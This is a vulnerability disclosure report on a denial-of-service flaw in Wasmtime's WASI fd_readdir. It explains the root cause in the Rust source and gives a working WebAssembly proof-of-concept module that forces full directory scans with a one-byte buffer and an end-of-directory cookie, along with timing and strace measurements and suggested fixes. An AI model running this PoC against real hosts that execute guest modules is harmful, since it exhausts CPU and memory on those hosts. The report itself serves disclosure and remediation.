# Wasmtime: WASI preview1 `fd_readdir` enumerates the entire preopened directory and stats every entry on every call, regardless of guest buffer size or cookie

## Summary

In Wasmtime v51.0.1, WASI preview1 `fd_readdir` (`crates/wasi/src/p1.rs`) materializes every entry of the directory into a host `Vec`, calling `metadata_hash_at` (a `statx`) for each entry, before it applies the guest-supplied `cookie` and copies at most `buf_len` bytes into guest memory. A guest that has been granted a preopened directory can therefore call `fd_readdir(fd, buf, buf_len = 1, cookie = u64::MAX)` — a one-byte buffer with a cookie past the end of the directory — and force the host to enumerate and stat all N entries even though zero entries are actually needed.

On a preopened directory containing 200,000 entries, one such call performs 200,014 `statx` and 888 `getdents64` syscalls on the host and takes 0.33 s, while no directory entry is copied to the guest at all (the cookie skips every entry). Twenty successive calls take 6.4 s (linear in the number of calls). The stream is removed from the descriptor table after every call, so no cookie can resume enumeration and every call repeats the full scan. The function never calls `consume_fuel`, so configuring hostcall fuel does not bound this work; the per-call `Vec` also allocates roughly 53–57 MB of host heap for a 200,000-entry directory.

Wasmtime's security policy explicitly considers denial of service during Wasm *execution* to be a security vulnerability, including "User-controlled memory exhaustion" (see *Relation to public advisories and fixes* below), and this sink is not covered by the existing hostcall-fuel advisories.

## Affected versions

- Wasmtime `<= 51.0.1`. Tested with the official v51.0.1 Linux release binary: `wasmtime 51.0.1 (af889753a 2026-12-04)`, SHA-256 `a29b54a6ab83f5d70d85af3f1315135ca573955a63e8b3296cd6ca8b374b6890`.
- Wasmtime `main` (checked 2026-12-09) contains the same enumerate-then-skip logic; no fix has been published or merged.

## Root cause

`crates/wasi/src/p1.rs`, `fd_readdir` (v51.0.1, lines 1948–2035):

```rust
let stream = self.filesystem().read_directory(fd.borrowed()).await?;
// ...
let mut dir = Vec::new();
for (entry, d_next) in self
    .table
    // remove iterator from table and use it directly:
    .delete(stream)?
    .into_iter()
    .zip(3u64..)
{
    let filesystem::DirectoryEntry { type_, name } = entry?;
    let metadata_hash = self
        .filesystem()
        .metadata_hash_at(fd.borrowed(), filesystem::PathFlags::empty(), name.clone())
        .await?;
    let d_type = type_.try_into().map_err(types::Error::trap)?;
    let d_namlen: u32 = name.len().try_into().map_err(|_| types::Errno::Overflow)?;
    dir.push((
        types::Dirent {
            d_next,
            d_ino: metadata_hash.lower,
            d_type,
            d_namlen,
        },
        name,
    ))
}

let mut buf = buf;
let mut cap = buf_len;
let mut dirent = vec![0; types::Dirent::guest_size() as usize];
for (ref entry, path) in head.into_iter().chain(dir.into_iter()).skip(cookie) {
    // ... copy at most `cap` bytes into guest memory and return
}
```

The loop that performs the per-entry syscalls runs to completion before `skip(cookie)` and before any byte is written to the guest buffer, so the cost depends only on the directory size, not on `buf_len` or `cookie`. `table.delete(stream)` discards the directory iterator, so the next call starts over. `consume_fuel` is not called anywhere in this function; it is used in other preview1 syscalls (iovec handling, `read_string`, `poll_oneoff`).

The same collect-before-return pattern exists in the preview2 host implementation, `crates/wasi/src/p2/host/filesystem.rs` `read_directory` (lines 148–205), which does `read_dir(d)?.map(...).collect::<Vec<_>>()` inside `run_blocking` before constructing the returned stream.

## Reproduction

The fixture module is 776 bytes and its loop body is a handful of Wasm instructions. It obtains the first preopened directory as fd 3 and calls `fd_readdir` with a one-byte buffer, an address inside linear memory, and `cookie = u64::MAX`:

```wat
(module
  (import "wasi_snapshot_preview1" "fd_readdir"
    (func $fd_readdir (param i32 i32 i32 i64 i32) (result i32)))
  (import "wasi_snapshot_preview1" "proc_exit" (func $proc_exit (param i32)))
  (memory (export "memory") 1)
  (func (export "_start") (local $i i32) (local $r i32)
    (local.set $i (i32.const 0))
    (block $done
      (loop $again
        (br_if $done (i32.ge_u (local.get $i) (i32.const 1)))
        (local.set $r (call $fd_readdir
          (i32.const 3)
          (i32.const 4096)
          (i32.const 1)
          (i64.const 4294967295)
          (i32.const 8192)))
        (br_if $done (i32.ne (local.get $r) (i32.const 0)))
        (local.set $i (i32.add (local.get $i) (i32.const 1)))
        (br $again)))
    (call $proc_exit (i32.const 0))))
```

The test directory `/dev/shm/wtm_s1_big` contains 200,000 regular files with 193-character names (created on tmpfs). The same binary and the same `--dir` preopen are used for the control and attack runs.

Control, module that only exits, no wasmtime syscall amplification:

```
$ /usr/bin/time -v wasmtime run --dir=/dev/shm/wtm_s1_big noop.wat
	User time (seconds): 0.00
	System time (seconds): 0.00
	Elapsed (wall clock) time (h:mm:ss or m:ss): 0:00.00
	Maximum resident set size (kbytes): 19404
exit=0
```

Control, 20 calls to `fd_readdir` with an invalid descriptor (fd 99), same big directory:

```
$ /usr/bin/time -v wasmtime run --dir=/dev/shm/wtm_s1_big readdir_fd99_20.wat
	User time (seconds): 0.00
	System time (seconds): 0.00
	Elapsed (wall clock) time (h:mm:ss or m:ss): 0:00.00
	Maximum resident set size (kbytes): 19732
exit=0
```

Attack, one call with fd 3, `buf_len = 1`, `cookie = u64::MAX`:

```
$ /usr/bin/time -v wasmtime run --dir=/dev/shm/wtm_s1_big readdir_fd3_1.wat
	User time (seconds): 0.08
	System time (seconds): 0.24
	Elapsed (wall clock) time (h:mm:ss or m:ss): 0:00.33
	Maximum resident set size (kbytes): 72844
exit=0
```

`strace -c` totals for that run (per-process attach lines omitted; totals are verbatim):

```
% time     seconds  usecs/call     calls    errors syscall
------ ----------- ----------- --------- --------- ----------------
 94.89    1.200078           6    200014         2 statx
  5.09    0.064315          72       888           getdents64
  0.03    0.000342          18        19         1 openat
------ ----------- ----------- --------- --------- ----------------
100.00    1.264735           6    200921         3 total
```

Attack, 5 calls (same fixture, loop bound 5):

```
$ /usr/bin/time -v wasmtime run --dir=/dev/shm/wtm_s1_big readdir_fd3_5.wat
	User time (seconds): 0.38
	System time (seconds): 1.24
	Elapsed (wall clock) time (h:mm:ss or m:ss): 0:01.65
	Maximum resident set size (kbytes): 76744
exit=0
```

Attack, 20 calls:

```
$ /usr/bin/time -v wasmtime run --dir=/dev/shm/wtm_s1_big readdir_fd3_20.wat
	User time (seconds): 1.54
	System time (seconds): 4.84
	Elapsed (wall clock) time (h:mm:ss or m:ss): 0:06.40
	Maximum resident set size (kbytes): 76900
exit=0
```

Immediate rerun of the 20-call case: 6.21 s, 76,904 KB, exit 0 — the cost is reproducible and linear at roughly 0.31 s per call. Control runs against the same directory (no call, invalid fd) stay at 0.00 s and 19–20 MB.

Summary of paired runs:

| Run | Calls | Wall | Max RSS | Host syscalls |
|---|---|---|---|---|
| noop, big dir preopen | 0 | 0.00 s | 19,404 KB | statx 13 / getdents 0 |
| invalid fd 99, big dir | 20 | 0.00 s | 19,732 KB | statx 13 / getdents 0 |
| valid fd 3, `buf_len=1`, cookie past EOF | 1 | 0.33 s | 72,844 KB | statx 200,014 / getdents64 888 |
| same | 5 | 1.65 s | 76,744 KB | — |
| same | 20 | 6.40 s | 76,900 KB | — |
| same, rerun | 20 | 6.21 s | 76,904 KB | — |

## Impact

This is an execution-time CPU and host-memory amplification triggered by a tiny guest module: K guest calls produce K full directory scans, each with one `statx` per entry and a host `Vec` of all names/`Dirent`s (~53–57 MB for 200,000 entries, growing linearly with N). A guest can drive this from a loop with negligible guest-side cost, and it is not bound by hostcall fuel even when the embedder enables fuel, because the path never calls `consume_fuel`. Directory sizes in the hundreds of thousands of entries are common in real deployments (dependency trees, build caches, mail/queue spools) and the preopen is a capability the embedder grants deliberately.

The policy relevance is direct: Wasmtime's *security-what-is-considered-a-security-vulnerability* document lists "Denial of service" as a security vulnerability at Wasm execution time (unlike compile time) and lists "User-controlled memory exhaustion" as an example. The same document requires embedders not to blindly trust guest values; here the cost is driven by a guest-chosen value (`cookie`) and buffer size that the host does not validate against the work performed.

CVSS 3.1: `AV:L/AC:L/PR:L/UI:N/S:U/C:N/I:N/A:H` = 5.5 (local embedding). In deployments where the module is received and executed server-side (FaaS, plugin hosting), `AV:N` gives 6.5.

## Relation to public advisories and fixes

- **GHSA-852m-cvvp-9p4w / CVE-2026-27204** (2026-02-24, "Wasmtime WASI implementations are vulnerable to guest-controlled resource exhaustion") introduced hostcall fuel (default 128 MiB per call), `max-resources`, `max-random-size`, and `max-http-fields-size`. This advisory class establishes that guest-driven resource exhaustion in WASI is in scope and that the intended mitigation is fuel/resource accounting. `fd_readdir` performs its host work without any `consume_fuel` call, so that mitigation does not cover this sink.
- **GHSA-96f6-r43r-8c24 / RUSTSEC-2026-0323 / CVE-2026-115386** (2026-10-02, low, "fd_readdir copies uninitialized struct padding into guest memory") is the same function but a different defect: the fix (PR #14487) only initializes the padding bytes of the `Dirent` structure. Enumeration order, per-entry `metadata_hash_at`, and the cookie-after-scan behavior are unchanged by that fix.
- **PR #14348** ("Trim readdir implementation to what WASI needs", 2026-09-16) is a refactor that still collects all entries before returning. **PR #15468** (2026-12-03) adds a dirent cache to the preview1 *component adapter*, but the Wasmtime CLI and native preview1 users go through `crates/wasi/src/p1.rs`, where no such cache exists.
- **GHSA-fc7q-w4mv-833p** ("Lists of zero-sized types consume no hostcall fuel; guest can stall host") and **GHSA-pv4f-cfmc-gph7** ("Fuel amplification: Cranelift LICM can cause execution time superlinear in fuel use") show that unaccounted host work that stalls the host is treated as a vulnerability of this class, in different sinks.

No advisory, issue, or merged fix covers the enumerate-and-stat-before-cookie behavior described here.

## Suggested fix

- Honor `cookie` and `buf_len` while streaming: skip entries by position without materializing the directory, and stop as soon as the guest buffer is full; do not compute `metadata_hash_at` for entries that will not be copied.
- Charge the host work to fuel (`consume_fuel` per entry, or account for the number of directory entries scanned), so that hostcall fuel bounds the syscall and allocation cost.
- Keep the directory iterator (or a per-fd snapshot) across calls keyed by cookie so that repeated `fd_readdir` calls with advancing cookies do not rescan the directory; fix the preview2 `read_directory` collect-before-return pattern at the same time.

## Severity

- CWE-400 (Uncontrolled Resource Consumption), CWE-770 (Allocation of Resources Without Limits or Throttling).
- CVSS 3.1: `CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:N/I:N/A:H` (5.5, Medium). For server-side execution of untrusted modules: `AV:N` = 6.5.
